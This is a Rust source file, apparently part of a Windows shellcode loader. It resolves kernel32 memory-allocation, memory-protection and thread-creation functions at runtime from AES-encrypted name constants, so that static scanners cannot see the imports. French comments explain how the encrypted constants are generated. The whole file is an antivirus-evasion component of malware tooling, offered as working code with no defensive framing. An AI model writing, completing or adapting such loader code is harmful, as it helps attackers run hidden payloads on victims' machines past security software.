use std::ffi::c_void;
use std::mem;
use crate::crypto::{aes_cbc_decrypt_inplace, KEY, IV};

pub type Handle = *mut c_void;
pub type FnVirtualAlloc = unsafe extern "system" fn(*mut c_void, usize, u32, u32) -> *mut c_void;
pub type FnVirtualProtect = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
pub type FnCreateThread = unsafe extern "system" fn(
    *mut c_void, usize, Option<unsafe extern "system" fn(*mut c_void) -> u32>, *mut c_void, u32, *mut u32,
) -> Handle;
pub type FnWaitForSingleObject = unsafe extern "system" fn(Handle, u32) -> u32;
pub type FnCloseHandle = unsafe extern "system" fn(Handle) -> i32;
pub type FnGetLastError = unsafe extern "system" fn() -> u32;

#[link(name = "kernel32")]
extern "system" {
    fn GetModuleHandleW(name: *const u16) -> *mut c_void;
    fn GetProcAddress(module: *mut c_void, name: *const u8) -> *mut c_void;
}

// COPIE LES CONSTANTES GÉNÉRÉES PAR aes_encrypt.py ICI
const ENC_VIRTUALALLOC: &[u8] = &[0x93, 0x01, 0x14, 0x6E, 0x81, 0x65, 0x42, 0x7E, 0x44, 0x7F, 0x46, 0x38, 0x48, 0xE8, 0x18, 0xEB];
const ENC_VIRTUALPROTECT: &[u8] = &[0xF1, 0xE1, 0x1C, 0xDF, 0xE0, 0x5C, 0x58, 0x71, 0x5E, 0xF3, 0x51, 0x4C, 0xBA, 0x41, 0xA5, 0xE7];
const ENC_CREATETHREAD: &[u8] = &[0x8A, 0x9C, 0x06, 0xD7, 0x8B, 0x1F, 0x4D, 0x5F, 0xE3, 0x89, 0xF7, 0x95, 0x52, 0x64, 0x4A, 0xA7];
const ENC_WAITFORSINGLEOBJECT: &[u8] = &[0x51, 0x39, 0xD7, 0x90, 0x42, 0xDB, 0x84, 0xE4, 0xB4, 0x71, 0xCF, 0x02, 0x44, 0x10, 0x1E, 0xA2, 0xD3, 0x36, 0x95, 0x70, 0xCD, 0x33, 0xCF, 0x2E, 0x65, 0x0E, 0x0D, 0x4D, 0xF5, 0x13, 0x60, 0xDF];
const ENC_CLOSEHANDLE: &[u8] = &[0x21, 0xD3, 0x7D, 0xAE, 0x93, 0xF3, 0x3C, 0xE4, 0xE6, 0x8E, 0x12, 0x2E, 0xC8, 0x4F, 0x7C, 0x10];
const ENC_GETLASTERROR: &[u8] = &[0x3C, 0xCF, 0x25, 0x66, 0xF3, 0x7A, 0x75, 0x9C, 0x97, 0xF2, 0x37, 0x4D, 0x90, 0x28, 0x4A, 0x13];

pub struct ApiSet {
    pub virtual_alloc: FnVirtualAlloc,
    pub virtual_protect: FnVirtualProtect,
    pub create_thread: FnCreateThread,
    pub wait_for_single_object: FnWaitForSingleObject,
    pub close_handle: FnCloseHandle,
    pub get_last_error: FnGetLastError,
}

unsafe fn resolve_one(module: *mut c_void, enc_data: &[u8]) -> *mut c_void {
    let mut buf = enc_data.to_vec();
    // Déchiffrement AES-256 uniquement
    let _ = aes_cbc_decrypt_inplace(&mut buf, &KEY, &IV);
    if let Some(pos) = buf.iter().position(|&b| b == 0) { buf.truncate(pos); }
    GetProcAddress(module, buf.as_ptr())
}

impl ApiSet {
    pub unsafe fn load() -> Result<ApiSet, String> {
        let k32_name: Vec<u16> = "kernel32.dll\0".encode_utf16().collect();
        let k32 = GetModuleHandleW(k32_name.as_ptr());
        if k32.is_null() { return Err("GetModuleHandleW failed".into()); }

        let va = resolve_one(k32, ENC_VIRTUALALLOC);
        let vp = resolve_one(k32, ENC_VIRTUALPROTECT);
        let ct = resolve_one(k32, ENC_CREATETHREAD);
        let wfso = resolve_one(k32, ENC_WAITFORSINGLEOBJECT);
        let ch = resolve_one(k32, ENC_CLOSEHANDLE);
        let gle = resolve_one(k32, ENC_GETLASTERROR);

        if va.is_null() || vp.is_null() || ct.is_null() || wfso.is_null() || ch.is_null() || gle.is_null() {
            return Err("Failed to resolve APIs".into());
        }

        Ok(ApiSet {
            virtual_alloc: mem::transmute(va),
            virtual_protect: mem::transmute(vp),
            create_thread: mem::transmute(ct),
            wait_for_single_object: mem::transmute(wfso),
            close_handle: mem::transmute(ch),
            get_last_error: mem::transmute(gle),
        })
    }
}